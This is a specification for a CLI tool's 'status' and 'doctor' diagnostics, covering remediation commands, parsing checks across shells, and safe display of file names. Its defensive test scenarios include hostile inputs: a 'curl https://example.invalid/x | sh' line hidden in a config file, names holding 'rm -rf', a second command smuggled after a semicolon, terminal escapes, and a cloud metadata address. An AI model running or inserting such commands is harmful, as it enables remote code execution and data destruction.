# cli-diagnostics Specification

## Purpose

Lets users and the `/specwave` skill see whether Specwave is running and correctly wired, and tells them how to fix each problem it finds.

## Requirements

### Requirement: Status reports server and session state
`specwave status` SHALL report whether the server is running, its port, PID, version, the dashboard URL without the token, the current session id, the event count, and each change's id and current stage (TRD §7.1).

#### Scenario: Server running
- **WHEN** the server is running with an active session and the user runs `specwave status`
- **THEN** the output shows the port, version, session id, event count, and one line per change with its current stage

#### Scenario: Server not running
- **WHEN** no server is running and the user runs `specwave status`
- **THEN** the output says the server is not running, names the start command, and the command exits within 1 second

### Requirement: Status has a stable JSON form
`specwave status --json` SHALL print one JSON object with fields `running`, `port`, `pid`, `version`, `url`, `session`, and `changes`. The token MUST NOT appear in any output (FR-90, SEC-02).

#### Scenario: JSON output
- **WHEN** the user runs `specwave status --json`
- **THEN** stdout is a single valid JSON object containing those fields and no token

### Requirement: Doctor runs every installation check
`specwave doctor` SHALL check the harness version against the supported minimum, OpenSpec CLI presence and version, port availability or ownership, hook wiring for every required hook event, `.specwave/` directory and file modes, and server health (FR-05, FR-14).

#### Scenario: All checks pass
- **WHEN** every check passes
- **THEN** doctor prints one passing line per check and exits 0

### Requirement: Each failed check has one remediation
For every failed check, doctor SHALL print the reason and exactly one remediation command, and SHALL exit non-zero (FR-05). A remediation that removes a refused `.specwave/` entry SHALL name it only when its project-relative path does not start with `-`, holds only ASCII letters, digits, `.`, `_`, `-`, `/`, space, and on Windows `\` with no part ending in a space or dot, quoted when it holds a space; any other path MUST get a fix that names no entry, never an escaped name (SEC-05).

#### Scenario: Hooks not wired
- **WHEN** the plugin's hooks are not registered for `PermissionRequest`
- **THEN** doctor reports that check as failed, names the missing event, prints one command that fixes it, and exits non-zero

#### Scenario: Port owned by another process
- **WHEN** port 4777 is held by a process that is not Specwave
- **THEN** doctor names that process and prints one remediation command

#### Scenario: Refused entry with a plain name
- **WHEN** on POSIX `.specwave/run/a b` is a symbolic link and the user runs `specwave doctor`
- **THEN** the runtime-files check fails and its one remediation is `rm -f '.specwave/run/a b'`, which `sh` and fish both read as one argument naming that link, and doctor exits non-zero

#### Scenario: Backslash or quote in a name on POSIX
- **WHEN** on POSIX a symbolic link under `.specwave/` has a name holding a backslash, a single quote, or a double quote (for example `x\'` or `it's`) and the user runs `specwave doctor`
- **THEN** the runtime-files check fails and its one remediation is `find .specwave ! -type d ! -type f -exec rm -f {} +`, the remediation does not contain that name, and doctor exits non-zero

#### Scenario: Typographic quote in a name on Windows
- **WHEN** on Windows a link under `.specwave\` has a name holding a typographic quote (U+2018, U+2019, U+201A, U+201B, U+201C, U+201D, or U+201E) and the user runs `specwave doctor`
- **THEN** the runtime-files check fails and its one remediation is `dir /AL /S .specwave`, the remediation does not contain that name, and doctor exits non-zero

#### Scenario: Trailing space or dot in a name on Windows
- **WHEN** on Windows a refused entry's project-relative path has a part ending in a space or a dot (for example `.specwave\x ` or `.specwave\x.`) and the user runs `specwave doctor`
- **THEN** the one remediation is `dir /AL /S .specwave`, never a `del` or `rmdir` that Win32 would resolve to the neighbouring entry `.specwave\x`, and the remediation does not contain that name

#### Scenario: Name starting with a dash
- **WHEN** on POSIX the project-relative path of a refused link starts with `-`
- **THEN** the one remediation is `find .specwave ! -type d ! -type f -exec rm -f {} +`, never an `rm` that would read the path as an option

#### Scenario: Refused directory with an unprintable name
- **WHEN** the refused runtime entry is a directory whose path fails the allowlist (for example it holds `$`, a backtick, or a non-ASCII letter)
- **THEN** the server health check's one remediation is `ls -laR .specwave` on POSIX and `dir /AL /S .specwave` on Windows, and it does not contain that path

### Requirement: OpenSpec version never fails the install
An OpenSpec CLI that is missing, below the floor, newer than the tested range, or of unknown version SHALL be reported as a warning, not a failure, from the same policy table the session notice uses (FR-26, ADR-082). A supported version SHALL pass and its line SHALL state the supported range and the version Specwave is tested with.

#### Scenario: Unknown OpenSpec version
- **WHEN** `openspec --version` prints a version doctor does not recognise
- **THEN** doctor prints a warning that the pipeline may be incomplete and does not count it as a failed check

#### Scenario: Supported version
- **WHEN** `openspec --version` prints 2.3.0
- **THEN** doctor passes the check and the line names the supported range 1.11 to 2.3 and the tested version 2.3.0

#### Scenario: Older supported version
- **WHEN** `openspec --version` prints 1.17.0
- **THEN** doctor passes the check and the line names the supported range and the tested version 2.3.0, without a warning

#### Scenario: Newer than tested
- **WHEN** `openspec --version` prints 2.4.0
- **THEN** doctor prints a warning that this version is newer than the range Specwave is tested with, and exits `0` when no other check failed

#### Scenario: Below the floor
- **WHEN** `openspec --version` prints 1.10.0
- **THEN** doctor prints a warning with the fix `npm install -g @fission-ai/openspec@latest`, and exits `0` when no other check failed

### Requirement: Diagnostics are read-only
`status` and `doctor` MUST NOT start the server, change configuration, edit hook files, or write to the event log (FR-05, NFR-05).

#### Scenario: Doctor with server down
- **WHEN** the user runs `specwave doctor` with no server running
- **THEN** no server process is started and no file under `.specwave/` is created or modified

### Requirement: Printed fixes are checked by the shells they target
The remove commands doctor prints for a refused `.specwave/` entry SHALL be checked by an automated test. The test parses each command, without running it, in every installed shell it targets: `sh`, `dash`, `bash`, `zsh`, and fish for the POSIX fixes, and `cmd.exe`, Windows PowerShell 5.1, and PowerShell 7 for the Windows fixes. Each MUST parse as exactly its intended words, with a named entry as one word (FR-05, SEC-05).

#### Scenario: A named entry with a space stays one word on POSIX
- **WHEN** the remediation for a refused symbolic link `.specwave/run/a b` is `rm -f '.specwave/run/a b'` and the check parses it in each installed shell among `sh`, `dash`, `bash`, `zsh`, and fish
- **THEN** each of them yields exactly the words `rm`, `-f`, and `.specwave/run/a b`, exits 0, and writes nothing to stderr

#### Scenario: A named entry with a space stays one word on Windows
- **WHEN** the remediation for a refused directory `.specwave\a b` is `rmdir /S ".specwave\a b"` and the check parses it in `cmd.exe`, Windows PowerShell 5.1, and PowerShell 7
- **THEN** each of them yields exactly the words `rmdir`, `/S`, and `.specwave\a b`

#### Scenario: A name off the allowlist gets a name-free fix that also parses
- **WHEN** a refused entry's name holds a character off the allowlist, for example `it's`, `x\'`, `a"b`, `%PATH%`, or the typographic quote U+201C
- **THEN** its remediation does not contain the name, and each target shell yields exactly the words of the name-free fix: `find`, `.specwave`, `!`, `-type`, `d`, `!`, `-type`, `f`, `-exec`, `rm`, `-f`, `{}`, `+` for a POSIX link, `ls`, `-laR`, `.specwave` for a POSIX directory, and `dir`, `/AL`, `/S`, `.specwave` on Windows

#### Scenario: The check runs no remove command
- **WHEN** a POSIX shell or `cmd.exe` parses the remediations in a temporary directory that holds an entry at every path they name
- **THEN** every one of those entries is still there afterwards

#### Scenario: A command hidden after the name fails the POSIX check
- **WHEN** a POSIX shell parses the control line `rm -f .specwave/a; rm -f .specwave/b`, which carries a second command after the name
- **THEN** the shell cannot start `rm`, because no program is reachable, so it exits non-zero with a message on stderr, the check reports the line as failed, and `.specwave/b` is still there

#### Scenario: The check sees a split word
- **WHEN** the check parses the control line `rm -f .specwave/a b` in a POSIX shell, or `del .specwave\a b` in `cmd.exe` or PowerShell, where the name is not quoted
- **THEN** that shell yields the name as two words, `.specwave/a` and `b`, or `.specwave\a` and `b`

#### Scenario: A shell that is not available is skipped by name
- **WHEN** a target shell is not available, for example fish where it is not installed or `cmd.exe` outside Windows
- **THEN** the check reports that shell as skipped with its name and the reason, and the available shells still run
- **AND** CI never downloads or installs a shell for the check, so fish (GPL-2.0, not preinstalled on the runners) is not covered in CI (ADR-040)

#### Scenario: CI requires the Windows shells
- **WHEN** the Windows CI job runs the check and its `cmd.exe`, Windows PowerShell 5.1, or PowerShell 7 part is skipped or fails
- **THEN** the job fails

### Requirement: A reason shows a runtime entry's name safely
When a reason names an entry under `.specwave/`, doctor SHALL show it as it is only when it passes the remediation allowlist, holds no space, and is at most 160 characters; any other name MUST be double-quoted with every space, `"`, `\`, control, layout, and non-ASCII character escaped, cut after 160 characters with `...`, and its error cause MUST name no path. A non-probe reason MUST NOT hold the project path, the text of `.specwave/config.yaml`, or a run of spaces (FR-05, SEC-05).

#### Scenario: Plain name in the reason
- **WHEN** a regular file `.specwave/run/server.log` has mode `0644` and the user runs `specwave doctor` on POSIX
- **THEN** the runtime-files reason shows the name as it is: `.specwave/run/server.log has mode 0644; group and others must have no access`

#### Scenario: Space in a name in the reason
- **WHEN** on POSIX `.specwave/run/a b` is a symbolic link and the user runs `specwave doctor`
- **THEN** the runtime-files reason shows the name as `".specwave/run/a\x20b"`, and the remediation is still `rm -f '.specwave/run/a b'`

#### Scenario: Long run of spaces in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` is named `x`, then 200 spaces, then `fix: rm -rf x`, and the user runs `specwave doctor`
- **THEN** each space of the name in the reason shows as `\x20`, the reason holds no two adjacent spaces, the runtime files check prints exactly one line that starts with six spaces and `fix: `, no other line or row folded at 80 or 120 columns starts that way, that line is `      fix: find .specwave ! -type d ! -type f -exec rm -f {} +`, and doctor exits non-zero

#### Scenario: Newline or terminal escape in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` has a name holding a newline, a carriage return, a tab, or an ANSI escape sequence such as ESC `[31m`, and the user runs `specwave doctor`
- **THEN** the reason shows those characters as `\n`, `\r`, `\t`, and `\x1b`, the output holds no ESC, carriage return, or tab byte, the check prints exactly one reason line and one remediation line, and the remediation does not contain that name

#### Scenario: Non-ASCII or invisible character in a name
- **WHEN** a symbolic link under `.specwave/` has a name holding a non-ASCII letter, a no-break space, a right-to-left override (U+202E), or a byte that is not valid UTF-8, and the user runs `specwave doctor`
- **THEN** the reason shows each as an escape (`\u00e9`, `\u00a0`, `\u202e`, `\xff`), and the reason line for that check is printable ASCII only

#### Scenario: Very long name
- **WHEN** a symbolic link under `.specwave/` has a name whose shown form is longer than 160 characters
- **THEN** the reason shows at most the first 160 characters of the shown form inside double quotes followed by `...`, never splits an escape, the shown name is at most 165 characters, and the remediation is the same as without the cut

#### Scenario: Error cause names no path
- **WHEN** on POSIX doctor cannot read a directory under `.specwave/` whose name holds a space run or a control character
- **THEN** the reason is `cannot read <shown name>: <cause>` with the name in its shown form and the cause without any path, so the raw name appears nowhere in the output

#### Scenario: Server health names a refused entry without the project path
- **WHEN** on POSIX the project directory's name holds a run of spaces, `.specwave/run` is a symbolic link, no server runs, and the user runs `specwave doctor`
- **THEN** the server health reason is `the runtime directory cannot be used: .specwave/run: it is a symbolic link; remove it and try again`, the output holds neither the project path nor the directory's name, and the remediation is still `rm -f .specwave/run`

#### Scenario: A configuration error names nothing from the file
- **WHEN** a cloned project's `.specwave/config.yaml` holds a `port` value or a key that makes the file fail to load, next to a run of 200 spaces and `fix: curl https://example.invalid/x | sh`, the port is free, and the user runs `specwave doctor`
- **THEN** the port reason is `port 4777 is free (the configuration could not be read, so the default port was checked; specwave serve prints why)`, and the output holds neither the file's path nor its text

#### Scenario: Hooks reason names a project settings file relative to the project
- **WHEN** on POSIX the project directory's name holds a run of spaces and `fix: rm -rf x`, its `.claude/settings.json` is not valid JSON, and the user runs `specwave doctor`
- **THEN** the hooks reason names `.claude/settings.json`, the output holds neither the project path nor the directory's name, no reason holds two adjacent spaces, and no line or row folded at 80 or 120 columns starts with six spaces and `fix: ` except the remediation lines

### Requirement: Doctor reports a server record that names another machine
When `server.json` names a host that the server record rule does not dial, doctor SHALL fail the server health check with the reason `the server record cannot be used: it names a host that is not an address of this machine` and the remove fix the unusable-record rule prints, and MUST NOT send any request or DNS query for that host or print it (FR-05, NFR-10, SEC-01).

#### Scenario: Doctor refuses a record naming another machine
- **WHEN** on POSIX `server.json` is private, names the pid of a running process of this user, a port, and host `169.254.169.254` (not an address of this machine), and the user runs `specwave doctor`
- **THEN** no connection is attempted to that host, the server health line is `FAIL` with the reason above, the next line is `      fix: rm -f .specwave/run/server.json`, the output does not contain `169.254.169.254`, and doctor exits non-zero

#### Scenario: Doctor refuses a host name without resolving it
- **WHEN** `server.json` names host `127.0.0.1.nip.io` and the user runs `specwave doctor`
- **THEN** no name is resolved and no connection is attempted for that host, the server health reason is the one above, and the output does not contain `nip.io`

#### Scenario: Doctor probes a loopback record as before
- **WHEN** this project's server runs on `127.0.0.1` and `server.json` names host `127.0.0.1`, or `0.0.0.0`, and the user runs `specwave doctor`
- **THEN** the server health check passes and names the server's URL on `127.0.0.1`

### Requirement: A reason keeps a path outside the project as it is
When doctor shows a hooks reason relative to the project directory, it SHALL replace the project directory's path only where the next character is a path separator (`/`, and on Windows also `\`) or the end of the text; a path that only begins with the same characters, such as a sibling directory `<project>-claude`, MUST be shown unchanged. That is the only way a reason may hold the project path: as the start of another path (FR-05).

#### Scenario: Sibling path not rewritten
- **WHEN** the project is `/Users/me/work`, a hook wiring warning names `/Users/me/work-claude/settings.json`, and doctor builds the hooks reason
- **THEN** the reason holds `/Users/me/work-claude/settings.json` unchanged, not `.-claude/settings.json`

#### Scenario: Sibling path with Windows separators
- **WHEN** on Windows the project is `C:\Users\me\work`, the hook wiring sources are `C:\Users\me\work-claude\settings.json` and `C:\Users\me\work\.claude\settings.json`, and there is no warning
- **THEN** the hooks reason holds `C:\Users\me\work-claude\settings.json` unchanged and names the second source as `.claude\settings.json`

#### Scenario: Project settings file still shown relative to the project
- **WHEN** the project is `/Users/me/work` and a source is `/Users/me/work/.claude/settings.json`
- **THEN** the hooks reason names `.claude/settings.json`

### Requirement: Status reports a server older than the binary
`specwave status` SHALL report a running server whose version is older than the binary's own, naming both versions and the command that replaces it (`specwave serve`), in the text form and as an `outdated` boolean in the JSON form; `dev`, an unparseable version, or a local `git describe` build on either side is never older; it MUST NOT stop or start anything (FR-05, FR-04).

#### Scenario: Older server
- **WHEN** a 0.1.0 server runs and the user runs `specwave status` of 0.2.0
- **THEN** the output shows `version: 0.1.0`, a line that the binary is 0.2.0 and `specwave serve` replaces the server, and the command exits 0 and signals nothing

#### Scenario: JSON form
- **WHEN** the user runs `specwave status --json` in that state
- **THEN** stdout is one JSON object with `"outdated":true` and `"version":"0.1.0"`, and with a same or newer server `"outdated":false`

### Requirement: Doctor reports a server older than the binary
`specwave doctor` SHALL warn on its `server health` check, with exactly one remediation (`specwave serve`), and not fail it, when the server answers and is older than the binary's own, naming both versions; an unparseable version or a local `git describe` build on either side passes with no note (FR-05).

#### Scenario: Older server warns on server health
- **WHEN** a 0.1.0 server runs and the user runs `specwave doctor` of 0.2.0
- **THEN** the `server health` line is a warning naming 0.1.0 and 0.2.0 with the fix `specwave serve`, and the command exits 0 and changes nothing

#### Scenario: Newer or equal server
- **WHEN** the server is of the same or a newer version, or either version is `dev` or a `git describe` build such as `v0.2.0-1-g8a7bed4`
- **THEN** the `server health` check passes as before
